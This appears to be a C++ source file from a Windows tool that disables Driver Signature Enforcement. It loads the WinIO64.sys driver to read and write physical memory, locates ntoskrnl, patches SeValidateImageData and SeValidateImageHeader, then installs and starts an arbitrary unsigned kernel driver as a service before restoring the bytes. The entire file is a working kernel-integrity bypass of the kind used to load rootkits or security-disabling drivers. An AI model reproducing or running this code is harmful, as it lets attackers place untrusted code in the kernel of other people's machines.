#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsvc.h>
#include <cstring>

#include "dse_hook.hpp"

namespace fs = std::filesystem;

namespace j4va {

DseHook::DseHook(ILogger& logger) : logger_(logger) {}

Result<uint64_t> DseHook::findNtoskrnlBase() {
    char mz[2]{};
    for (uint64_t i = 0; i < 0x200000000ULL; i += 0x100000) {
        if (winio_.readPhysical(i, mz, 2).isOk() && mz[0] == 'M' && mz[1] == 'Z') {
            return Result<uint64_t>::ok(i);
        }
    }
    return Result<uint64_t>::err(ERROR_NOT_FOUND, "Could not find ntoskrnl physical base");
}

Result<DseInfo> DseHook::disable(const fs::path& winioDriverPath) {
    DseInfo info;
    info.patchSize = PATCH_SIZE;
    logger_.info("Loading WinIO64.sys...");
    auto loadResult = winio_.load(winioDriverPath);
    if (loadResult.isErr())
        return Result<DseInfo>::err(loadResult.error());
    logger_.info("Scanning for ntoskrnl physical base...");
    auto baseResult = findNtoskrnlBase();
    if (baseResult.isErr()) {
        winio_.unload();
        return Result<DseInfo>::err(baseResult.error());
    }
    uint64_t ntosBase = baseResult.value();
    logger_.info("ntoskrnl physical base found");
    auto dataResult = winio_.findPattern(ntosBase, PATTERN_SEARCH_RANGE,
                                          SE_VALIDATE_IMAGE_DATA_PATTERN,
                                          sizeof(SE_VALIDATE_IMAGE_DATA_PATTERN));
    if (dataResult.isErr()) {
        winio_.unload();
        return Result<DseInfo>::err(ERROR_NOT_FOUND,
            "Could not find SeValidateImageData pattern");
    }
    uint64_t dataPa = dataResult.value();
    logger_.info("SeValidateImageData found");
    auto headerResult = winio_.findPattern(ntosBase, PATTERN_SEARCH_RANGE,
                                            SE_VALIDATE_IMAGE_HEADER_PATTERN,
                                            sizeof(SE_VALIDATE_IMAGE_HEADER_PATTERN));
    if (headerResult.isErr()) {
        winio_.unload();
        return Result<DseInfo>::err(ERROR_NOT_FOUND,
            "Could not find SeValidateImageHeader pattern");
    }
    uint64_t headerPa = headerResult.value();
    logger_.info("SeValidateImageHeader found");
    
    auto readData = winio_.readPhysical(dataPa, originalData_, PATCH_SIZE);
    if (readData.isErr() || !readData.value()) {
        winio_.unload();
        return Result<DseInfo>::err(ERROR_READ_FAULT, "Failed to read original SeValidateImageData bytes");
    }
    
    auto readHeader = winio_.readPhysical(headerPa, originalHeader_, PATCH_SIZE);
    if (readHeader.isErr() || !readHeader.value()) {
        winio_.unload();
        return Result<DseInfo>::err(ERROR_READ_FAULT, "Failed to read original SeValidateImageHeader bytes");
    }
    
    dataPa_ = dataPa;
    headerPa_ = headerPa;
    
    info.imageBase = dataPa;
    info.imageSize = headerPa;
    info.patchAddress = dataPa;
    info.originalValue = *reinterpret_cast<uint32_t*>(originalData_);
    info.patchedValue = 0;
    info.variableName = "SeValidateImageData+Header";
    
    winio_.writePhysical(dataPa, PATCH_BYTES, PATCH_SIZE);
    winio_.writePhysical(headerPa, PATCH_BYTES, PATCH_SIZE);
    patched_ = true;
    logger_.ok("Patched SeValidateImageData & SeValidateImageHeader");

    return Result<DseInfo>::ok(info);
}

Result<bool> DseHook::loadDriverAtomic(const fs::path& targetDriverPath,
                                         const std::wstring& targetSvcName) {
    if (!patched_)
        return Result<bool>::err(ERROR_INVALID_STATE, "DSE not patched yet");
    logger_.info("Loading target driver via DSE Hook...");
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm)
        return Result<bool>::err(Error::lastWin32("OpenSCManager failed"));
    SC_HANDLE old = OpenServiceW(scm, targetSvcName.c_str(), SERVICE_ALL_ACCESS);
    if (old) {
        SERVICE_STATUS ss{};
        if (ControlService(old, SERVICE_CONTROL_STOP, &ss)) {
            Sleep(1200);
        }
        DeleteService(old);
        CloseServiceHandle(old);
    }

    std::wstring pathW = targetDriverPath.wstring();
    SC_HANDLE svc = CreateServiceW(scm, targetSvcName.c_str(),
                                    L"DSE Hook Target Driver",
                                    SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER,
                                    SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
                                    pathW.c_str(),
                                    nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!svc) {
        CloseServiceHandle(scm);
        return Result<bool>::err(Error::lastWin32("CreateService(target) failed"));
    }

    bool ok = true;
    if (!StartServiceW(svc, 0, nullptr)) {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_ALREADY_RUNNING) {
            logger_.info("Driver already running.");
        } else {
            DeleteService(svc);
            CloseServiceHandle(svc);
            CloseServiceHandle(scm);
            return Result<bool>::err(err, "StartService(target) failed");
        }
    }

    SERVICE_STATUS_PROCESS ssp{};
    DWORD needed = 0;
    if (QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO,
            reinterpret_cast<LPBYTE>(&ssp), sizeof(ssp), &needed) &&
        ssp.dwCurrentState == SERVICE_RUNNING) {
        logger_.info("Target driver is RUNNING.");
    }

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);

    auto restoreData = winio_.writePhysical(dataPa_, originalData_, PATCH_SIZE);
    auto restoreHeader = winio_.writePhysical(headerPa_, originalHeader_, PATCH_SIZE);
    
    if ((restoreData.isOk() && restoreData.value()) &&
        (restoreHeader.isOk() && restoreHeader.value())) {
        patched_ = false;
        logger_.ok("Kernel patches restored");
    } else {
        logger_.warn("Failed to restore kernel patches");
    }
    if (ok) {
        logger_.ok("Target driver loaded successfully via DSE Hook");
    }

    return Result<bool>::ok(ok);
}

Result<void> DseHook::restore(const DseInfo& /*info*/) {
    if (!patched_) {
        return Result<void>::ok();
    }
    
    auto restoreData = winio_.writePhysical(dataPa_, originalData_, PATCH_SIZE);
    if (restoreData.isErr() || !restoreData.value()) {
        logger_.error("Failed to restore SeValidateImageData original bytes");
        return Result<void>::err(ERROR_WRITE_FAULT, "SeValidateImageData restore failed");
    }
    
    auto restoreHeader = winio_.writePhysical(headerPa_, originalHeader_, PATCH_SIZE);
    if (restoreHeader.isErr() || !restoreHeader.value()) {
        logger_.error("Failed to restore SeValidateImageHeader original bytes");
        return Result<void>::err(ERROR_WRITE_FAULT, "SeValidateImageHeader restore failed");
    }
    
    patched_ = false;
    logger_.ok("DSE Hook patches restored (SeValidateImageData & SeValidateImageHeader)");
    return Result<void>::ok();
}

void DseHook::cleanup() {
    winio_.unload();
    patched_ = false;
}

} // namespace j4va
